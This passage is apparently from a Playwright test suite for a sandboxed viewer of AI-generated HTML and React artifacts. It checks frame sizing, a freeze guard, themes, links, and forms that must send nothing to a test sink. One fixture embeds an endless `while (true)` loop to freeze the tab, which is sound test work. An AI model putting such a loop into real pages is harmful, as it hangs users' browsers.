    await openArtifact(page, "h-react-vh", { viewport: { width: 1280, height: 800 } });
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Hi");
    await page.waitForTimeout(900);
    const heights = await sampleFrameHeights(page);
    expect(heights[0]!).toBeGreaterThanOrEqual(460);
    expect(heights[0]!).toBeLessThanOrEqual(650);
    expect(heights[1]).toBe(heights[0]);
    expect(heights[2]).toBe(heights[0]);
  });

  test("content with a real 900px height gets exactly 900px", async ({ page }) => {
    makeArtifact(
      "h-real-900",
      "html",
      `<!doctype html><html><body style="margin:0"><div id="ok" style="height:900px">Tall</div></body></html>`,
      "Real 900px",
    );
    await openArtifact(page, "h-real-900", { viewport: { width: 1280, height: 800 } });
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Tall");
    await expect
      .poll(async () =>
        page.locator("iframe.artifact-frame").evaluate((el) => Math.round(el.getBoundingClientRect().height)),
      )
      .toBe(900);
    const heights = await sampleFrameHeights(page, 2, 400);
    expect(heights).toEqual([900, 900]);
  });

  test("content that grows and shrinks later changes the frame both ways", async ({ page }) => {
    makeArtifact(
      "h-toggle",
      "html",
      `<!doctype html><html><body style="margin:0">
        <div style="height:200px"><button id="toggle" type="button">Toggle</button></div>
        <div id="extra" style="display:none;height:400px">More</div>
        <script>
          document.getElementById("toggle").addEventListener("click", function() {
            var el = document.getElementById("extra");
            el.style.display = el.style.display === "none" ? "block" : "none";
          });
        </script>
      </body></html>`,
      "Collapsible",
    );
    await openArtifact(page, "h-toggle", { viewport: { width: 1280, height: 800 } });
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#toggle")).toBeVisible();
    await expect
      .poll(async () =>
        page.locator("iframe.artifact-frame").evaluate((el) => Math.round(el.getBoundingClientRect().height)),
      )
      .toBe(200);

    await inner.locator("#toggle").click();
    await expect
      .poll(async () =>
        page.locator("iframe.artifact-frame").evaluate((el) => Math.round(el.getBoundingClientRect().height)),
      )
      .toBe(600);

    await inner.locator("#toggle").click();
    await expect
      .poll(async () =>
        page.locator("iframe.artifact-frame").evaluate((el) => Math.round(el.getBoundingClientRect().height)),
      )
      .toBe(200);
  });
});

// ---------------------------------------------------------------------------
// Freeze guard: a tab that froze must not auto-run the same version again
// ---------------------------------------------------------------------------

test.describe("Freeze guard — frozen artifact does not auto-run on reopen", () => {
  async function runningMarks(page: Page): Promise<string[]> {
    return page.evaluate(() =>
      Object.keys(window.localStorage).filter((k) => k.startsWith("reef.artifact-running:")),
    );
  }

  test("normal visit, reload, and leaving leave no mark behind", async ({ page }) => {
    makeArtifact("fg-ok", "html", `<p id="ok">Healthy</p>`, "Healthy page");
    await openArtifact(page, "fg-ok");
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Healthy");

    // Reload: pagehide clears the mark so the reloaded page opens normally.
    await page.reload();
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Healthy");
    await expect(page.getByText(/may have stopped the page from responding/)).toHaveCount(0);

    // Leaving via client-side navigation clears the mark.
    await page.locator(".page-bar-crumb").click();
    await expect(page).toHaveURL(/\/app\/s\/personal$/);
    await expect.poll(() => runningMarks(page)).toEqual([]);
  });

  test("reopening after a frozen tab skips the frame until Show it anyway is clicked", async ({
    page,
    context,
  }, testInfo) => {
    const loopSource = `<!doctype html><html><body><p>Spinning</p><script>setTimeout(function(){ while (true) {} }, 50);</script></body></html>`;
    makeArtifact("fg-loop", "html", loopSource, "Looping page");
    await openArtifact(page, "fg-loop");
    // Wait until the viewer script has actually been served and the inner loop has stalled the tab.
    await expect.poll(() => harness.viewLibCalls).toContain("viewer.js");
    await page.waitForTimeout(800);

    if (testInfo.project.name === "chromium") {
      // Chromium isolates the viewer frame, so closing the tab cleanly would fire
      // pagehide; verify the mark was written while open and simulate a killed tab
      // by inspecting the mark on a second page while the first is still open.
      const second = await context.newPage();
      await second.goto(`${harness.appOrigin}/app/s/personal/artifact/fg-loop`);
      await expect(second.locator("h1.reading-title")).toBeVisible();
      await expect(
        second.getByText("This artifact may have stopped the page from responding last time."),
      ).toBeVisible();
      await expect(second.getByRole("button", { name: "Show it anyway" })).toBeVisible();
      await expect(second.locator("iframe.artifact-frame")).toHaveCount(0);
      // Source and history still work without running the frame.
      await second.getByRole("button", { name: "Source", exact: true }).click();
      await expect(second.locator("pre code")).toHaveText(loopSource);
      await second.getByRole("button", { name: "History", exact: true }).click();
      await expect(second.getByText("Version 1 (current)")).toBeVisible();
      await second.close();
      return;
    }

    // Firefox and WebKit: the tab is genuinely frozen; close it and reopen in the same context.
    // The guard counts two seconds of standstill as frozen, less than a person waits.
    await page.waitForTimeout(2_500);
    await page.close();
    const reopened = await context.newPage();
    await reopened.goto(`${harness.appOrigin}/app/s/personal/artifact/fg-loop`);
    await expect(reopened.locator("h1.reading-title")).toBeVisible();
    await expect(
      reopened.getByText("This artifact may have stopped the page from responding last time."),
    ).toBeVisible();
    await expect(reopened.getByRole("button", { name: "Show it anyway" })).toBeVisible();
    await expect(reopened.locator("iframe.artifact-frame")).toHaveCount(0);

    // Source, history, and delete controls stay usable.
    await reopened.getByRole("button", { name: "Source", exact: true }).click();
    await expect(reopened.locator("pre code")).toHaveText(loopSource);
    await reopened.getByRole("button", { name: "History", exact: true }).click();
    await expect(reopened.getByText("Version 1 (current)")).toBeVisible();
    await expect(reopened.getByRole("button", { name: "Delete this artifact…" })).toBeVisible();
    await reopened.close();
  });

  test("Show it anyway loads the frame and clears the mark when leaving", async ({ page }) => {
    makeArtifact("fg-anyway", "html", `<p id="ok">Safe now</p>`, "Recovered page");
    await page.addInitScript(() => {
      window.localStorage.setItem("reef.artifact-running:personal/fg-anyway@1", "1");
    });
    await page.goto(`${harness.appOrigin}/app/s/personal/artifact/fg-anyway`);
    await expect(
      page.getByText("This artifact may have stopped the page from responding last time."),
    ).toBeVisible();
    await expect(page.locator("iframe.artifact-frame")).toHaveCount(0);

    await page.getByRole("button", { name: "Show it anyway" }).click();
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Safe now");

    await page.locator(".page-bar-crumb").click();
    await expect(page).toHaveURL(/\/app\/s\/personal$/);
    await expect.poll(() => runningMarks(page)).toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// What assistants commonly write: forms, links, no dark mode, growing lists
// ---------------------------------------------------------------------------

test.describe("Ordinary artifacts work as their maker meant", () => {
  const frameHeight = (page: Page) =>
    page.locator("iframe.artifact-frame").evaluate((el) => Math.round(el.getBoundingClientRect().height));

  test("a form's own handler runs, and still nothing is sent", async ({ page }) => {
    makeArtifact(
      "o-form",
      "react",
      `import { useState } from "react";
       export default function Todo() {
         const [items, setItems] = useState<string[]>([]);
         return <form action="${harness.sinkOrigin}/form" onSubmit={(e) => { e.preventDefault(); setItems([...items, "milk"]); }}>
           <input id="what" /><button id="add">Add</button><p id="count">{items.length}</p></form>;
       }`,
    );
    await openArtifact(page, "o-form");
    const inner = innerArtifactFrame(page);
    await inner.locator("#add").click();
    await inner.locator("#what").press("Enter");
    await expect(inner.locator("#count")).toHaveText("2");
    expect(harness.sinkRequests).toEqual([]);
  });

  for (const [id, kind, source, handlesDark] of [
    ["o-light-html", "html", `<style>body{background:#f5f5f5}</style><p id="t">Text</p>`, false],
    ["o-light-react", "react", `export default () => <div className="bg-white p-6"><p id="t">Text</p></div>;`, false],
    ["o-dark-html", "html", `<style>@media (prefers-color-scheme: dark){body{background:#111}}</style><p id="t">Text</p>`, true],
    ["o-dark-react", "react", `export default () => <div className="bg-white dark:bg-black p-6"><p id="t">Text</p></div>;`, true],
  ] as const) {
    test(`${id} gets ${handlesDark ? "the dark" : "a light"} canvas in the dark theme`, async ({ page }) => {
      makeArtifact(id, kind, source);
      await openArtifact(page, id, { theme: "dark" });
      const text = innerArtifactFrame(page).locator("#t");
      await expect(text).toBeVisible();
      const bright = await text.evaluate((el) => {
        const [r] = getComputedStyle(el).color.match(/\d+/g)!.map(Number);
        return r! > 128;
      });
      expect(bright).toBe(handlesDark);
      const canvas = await page
        .frameLocator("iframe.artifact-frame")
        .locator("iframe")
        .evaluate((el) => getComputedStyle(el).backgroundColor);
      expect(canvas).toBe(handlesDark ? "rgb(10, 10, 10)" : "rgb(255, 255, 255)");
    });
  }

  test("a list that keeps growing, then keeps shrinking, never gets cut off", async ({ page }) => {
    makeArtifact(
      "o-list",
      "html",
      `<!doctype html><html><body style="margin:0"><button id="add" style="display:block;height:100px">+</button><button id="del" style="display:block;height:100px">-</button><div id="list"></div>
       <script>
         document.getElementById("add").onclick = function () { var d = document.createElement("div"); d.style.height = "50px"; document.getElementById("list").appendChild(d); };
         document.getElementById("del").onclick = function () { document.getElementById("list").lastChild.remove(); };
       </script></body></html>`,
    );
    await openArtifact(page, "o-list");
    const inner = innerArtifactFrame(page);
    await expect.poll(() => frameHeight(page)).toBe(200);
    for (const height of [250, 300, 350, 400]) {
      await inner.locator("#add").click();
      await expect.poll(() => frameHeight(page)).toBe(height);
    }
    for (const height of [350, 300, 250]) {
      await inner.locator("#del").click();
      await expect.poll(() => frameHeight(page)).toBe(height);
    }
  });

  test("links: a table of contents works, and a link elsewhere is explained", async ({ page }) => {
    makeArtifact(
      "o-links",
      "html",
      `<!doctype html><html><body><a id="toc" href="#end">End</a> <a id="out" href="${harness.sinkOrigin}/out"><b>Elsewhere</b></a>
       <a id="own" href="#own-handler" onclick="event.preventDefault();this.textContent='handled'">Own</a>
       <div style="height:300px"></div><h2 id="end">The end</h2></body></html>`,
    );
    await openArtifact(page, "o-links");
    const inner = innerArtifactFrame(page);
    await inner.locator("#toc").click();
    await expect(inner.locator("#end")).toBeVisible();
    // Chromium drops a click made within a few frames of a scroll, faster than
    // a person can click, so this one tries again.
    await expect(async () => {
      await inner.locator("#own").click();
      await expect(inner.locator("#own")).toHaveText("handled", { timeout: 500 });
    }).toPass();
    await inner.locator("#out").click();
    await expect(page.getByRole("alert")).toContainText(`${harness.sinkOrigin}/out`);
    await expect(inner.locator("#end")).toBeVisible();
    expect(harness.sinkRequests).toEqual([]);
  });

  test("a slow device still shows the artifact", async ({ page }) => {
    makeArtifact("o-slow", "html", "<!doctype html><html><body><p id='ok'>Shown</p></body></html>");
    // The page stands still just after it creates the frame, long enough for
    // the frame to say it is ready before the page goes on.
    await page.addInitScript(() => {
      if (window !== window.top) return;
      new MutationObserver((changes) => {
        for (const node of changes.flatMap((change) => Array.from(change.addedNodes))) {
          if (!(node instanceof Element)) continue;
          if (!node.matches("iframe") && !node.querySelector("iframe")) continue;
          const end = performance.now() + 300;
          while (performance.now() < end);
        }
      }).observe(document, { childList: true, subtree: true });
    });
    await openArtifact(page, "o-slow");
    await expect(innerArtifactFrame(page).locator("#ok")).toBeVisible();
  });

  test("an early error does not hide a page that otherwise shows", async ({ page }) => {
    makeArtifact(
      "o-early",
      "html",
      `<!doctype html><html><head><script>localStorage.getItem("x");</script></head><body style="margin:0"><div id="ok" style="height:320px">Still here</div></body></html>`,
    );
    await openArtifact(page, "o-early");
    await expect(page.getByRole("alert")).toBeVisible();
    await expect.poll(() => frameHeight(page)).toBe(320);
  });

  test("a harmless ResizeObserver notice is not shown as a failure", async ({ page }) => {
    makeArtifact(
      "o-notice",
      "html",
      `<!doctype html><html><body><p id="ok">Fine</p><script>
         window.dispatchEvent(new ErrorEvent("error", { message: "ResizeObserver loop completed with undelivered notifications." }));
         document.getElementById("ok").textContent = "Dispatched";
       </script></body></html>`,
    );
    await openArtifact(page, "o-notice");
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Dispatched");
    await page.waitForTimeout(300);
    await expect(page.getByRole("alert")).toHaveCount(0);
  });

  test("a blocked library is named", async ({ page }) => {
    makeArtifact(
      "o-blocked",
      "html",
      `<!doctype html><html><head><script src="https://cdn.tailwindcss.com"></script></head><body><p>Plain</p></body></html>`,
    );
    await openArtifact(page, "o-blocked");
    await expect(page.getByRole("alert")).toContainText("cdn.tailwindcss.com");
  });

  test("an icon that does not exist is named", async ({ page }) => {
    makeArtifact(
      "o-icon",
      "react",
      `import { Github } from "lucide-react"; export default () => <Github />;`,
    );
    await openArtifact(page, "o-icon");
    await expect(page.getByRole("alert")).toContainText('no icon "Github"');
  });

  // A development build of React starts every page twice. The second start can
  // come after the viewer said "ready", and then the artifact never loads.
  test("the app is a production build: it asks for each thing once", async ({ page }) => {
    makeArtifact("o-once", "html", `<p id="ok">Fine</p>`);
    const asked: string[] = [];
    page.on("request", (request) => {
      const path = new URL(request.url()).pathname;
      if (path.startsWith("/api/")) asked.push(path);
    });
    await openArtifact(page, "o-once");
    await expect(innerArtifactFrame(page).locator("#ok")).toBeVisible();
    expect(asked).toContain("/api/artifacts/personal/o-once");
    expect(asked.filter((path, at) => asked.indexOf(path) !== at)).toEqual([]);
  });

  test("a tab in the background leaves no freeze mark", async ({ page }) => {
    makeArtifact("o-hidden", "html", `<p id="ok">Fine</p>`);
    await openArtifact(page, "o-hidden");
    await expect(innerArtifactFrame(page).locator("#ok")).toBeVisible();
    const marks = () =>
      page.evaluate(() => Object.keys(localStorage).filter((key) => key.startsWith("reef.artifact-running:")).length);
    await expect.poll(marks).toBe(1);
    const turn = (state: string) =>
      page.evaluate((value) => {
        Object.defineProperty(document, "visibilityState", { configurable: true, value });
        document.dispatchEvent(new Event("visibilitychange"));
      }, state);
    await turn("hidden");
    expect(await marks()).toBe(0);
    await turn("visible");
    expect(await marks()).toBe(1);
  });
});
